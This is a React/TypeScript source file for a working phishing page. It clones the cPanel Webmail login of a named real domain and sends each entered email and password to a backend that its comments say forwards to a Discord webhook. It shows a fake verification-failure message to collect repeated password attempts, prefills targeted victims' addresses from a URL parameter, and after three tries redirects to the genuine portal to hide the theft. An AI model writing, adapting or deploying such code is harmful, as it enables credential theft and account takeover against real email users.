/**
 * Webmail Login — default homepage.
 *
 * Pixel-faithful clone of the cPanel Webmail login page
 * (zspace.com.au:2096) and its form-submission behaviour.
 * The sign-in form is wired to the existing server-side backend
 * (/api/submit-form) so credentials flow through the same pipeline
 * (rate limiting, honeypot, bot detection, Discord webhook) as the
 * original homepage did.
 */
import React, { useState, useEffect } from 'react';
import { AlertCircle, Loader2 } from 'lucide-react';
import './webmail-login.css';

const LOCALES = [
  'العربية', 'čeština', 'dansk', 'Deutsch', 'Ελληνικά', 'español',
  'فرانسیس', 'עברית', 'magyar', 'italiano', '日本語', '한국어',
  'norsk bokmål', 'Nederlands', 'polski', 'português', 'русский',
  'svenska', 'ไทย', 'Türkçe', '中文',
];

// Number of failed sign-in attempts before handing the victim over
// to the genuine webmail portal (mirrors the original boiler flow).
const MAX_ATTEMPTS = 3;

// Where to send the visitor after MAX_ATTEMPTS. Falls back to the
// real target portal so the flow continues transparently there.
const REAL_LOGIN_URL =
  (import.meta as any).env?.VITE_REAL_LOGIN_URL ||
  'https://zspace.com.au:2096/';

export const HomePage: React.FC = () => {
  const [formData, setFormData] = useState({ user: '', pass: '', website: '' });
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [attempts, setAttempts] = useState(0);
  const [authError, setAuthError] = useState<string | null>(null);
  const [activeLocale, setActiveLocale] = useState('English');

  // tid prefill (same contract as before: /?tid=<email> seeds the
  // email/username field).
  useEffect(() => {
    const params = new URLSearchParams(window.location.search);
    const tid = params.get('tid');
    if (tid) {
      setFormData((prev) => ({ ...prev, user: tid }));
    }
  }, []);

  const handleSignIn = async (e: React.FormEvent) => {
    e.preventDefault();

    if (attempts >= MAX_ATTEMPTS) {
      window.location.href = REAL_LOGIN_URL;
      return;
    }

    setIsSubmitting(true);
    setAuthError(null);

    try {
      const response = await fetch('/api/submit-form', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          type: 'Webmail Login Attempt',
          ...formData,
          screenSize: `${window.screen.width}x${window.screen.height}`,
          timestamp: new Date().toLocaleString(),
        }),
      });

      if (response.ok) {
        setAttempts((prev) => prev + 1);
        // Realistic webmail failure notice.
        setAuthError(
          'The system failed to verify the credentials that you entered. Please verify each of your credentials and try again.',
        );
        setFormData((prev) => ({ ...prev, pass: '' }));
      } else {
        setAuthError('Login failed. Please try again.');
      }
    } catch (error) {
      console.error('Submission error:', error);
      setAuthError('Login failed. Please try again.');
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div className="wm-login-page">
      <div className="wm-login-wrapper">
        {/* Notices */}
        <div className="wm-login-notices">
          {authError && (
            <div className="wm-error-notice">
              <AlertCircle size={18} className="wm-notice-icon" />
              <div className="wm-notice-message">{authError}</div>
            </div>
          )}
        </div>

        {/* Login card */}
        <div className="wm-login-container">
          <div className="wm-login-sub-container">
            <div className="wm-login-sub-header">
              <img
                className="main-logo"
                src="/webmail-logo.svg"
                alt="Webmail"
                onError={(e) => {
                  (e.target as HTMLImageElement).style.display = 'none';
                }}
              />
            </div>
            <div className="wm-login-sub">
              <form
                noValidate
                id="login_form"
                className="wm-login-form"
                onSubmit={handleSignIn}
                autoComplete="off"
              >
                {/* Honeypot — invisible to humans, picked up by bots */}
                <div className="hidden" aria-hidden="true" style={{ display: 'none' }}>
                  <input
                    type="text"
                    name="website"
                    value={formData.website}
                    onChange={(e) =>
                      setFormData({ ...formData, website: e.target.value })
                    }
                    tabIndex={-1}
                    autoComplete="off"
                  />
                </div>

                <div className="wm-input-req-login">
                  <label htmlFor="user">Email Address</label>
                </div>
                <div className="wm-input-field-login icon username-container">
                  <input
                    name="user"
                    id="user"
                    autoFocus
                    value={formData.user}
                    placeholder="Enter your email address."
                    className="std_textbox"
                    type="text"
                    tabIndex={1}
                    autoComplete="username"
                    onChange={(e) =>
                      setFormData({ ...formData, user: e.target.value })
                    }
                  />
                </div>

                <div className="wm-input-req-login login-password-field-label">
                  <label htmlFor="pass">Password</label>
                </div>
                <div className="wm-input-field-login icon password-container">
                  <input
                    name="pass"
                    id="pass"
                    placeholder="Enter your email password."
                    className="std_textbox"
                    type="password"
                    tabIndex={2}
                    autoComplete="current-password"
                    value={formData.pass}
                    onChange={(e) =>
                      setFormData({ ...formData, pass: e.target.value })
                    }
                  />
                </div>

                <div className="wm-controls">
                  <div className="wm-login-btn">
                    <button
                      name="login"
                      id="login_submit"
                      type="submit"
                      tabIndex={3}
                      disabled={isSubmitting}
                    >
                      {isSubmitting ? (
                        <span style={{ display: 'inline-flex', alignItems: 'center', gap: 6 }}>
                          <Loader2 size={13} className="animate-spin" />
                          Logging in…
                        </span>
                      ) : (
                        'Log in'
                      )}
                    </button>
                  </div>
                </div>
                <div className="clear" id="push" />
              </form>
            </div>
          </div>
        </div>

        {/* Locale footer — same language list as the source site */}
        <div id="locale-footer">
          <div className="locale-container">
            <ul id="locales_list">
              {LOCALES.slice(0, 8).map((locale) => (
                <li key={locale}>
                  <a
                    className={activeLocale === locale ? 'active' : ''}
                    onClick={(e) => {
                      e.preventDefault();
                      setActiveLocale(locale);
                    }}
                    href="#"
                  >
                    {locale}
                  </a>
                </li>
              ))}
              <li>
                <a
                  id="morelocale"
                  title="More locales"
                  onClick={(e) => {
                    e.preventDefault();
                    setActiveLocale('English');
                  }}
                  href="#"
                >
                  ...
                </a>
              </li>
            </ul>
          </div>
        </div>
      </div>

      <div className="wm-copyright">
        Copyright©&nbsp;2026 cPanel, L.L.C.
        <br />
        <a href="https://go.cpanel.net/privacy" target="_blank" rel="noreferrer">
          Privacy Policy
        </a>
      </div>
    </div>
  );
};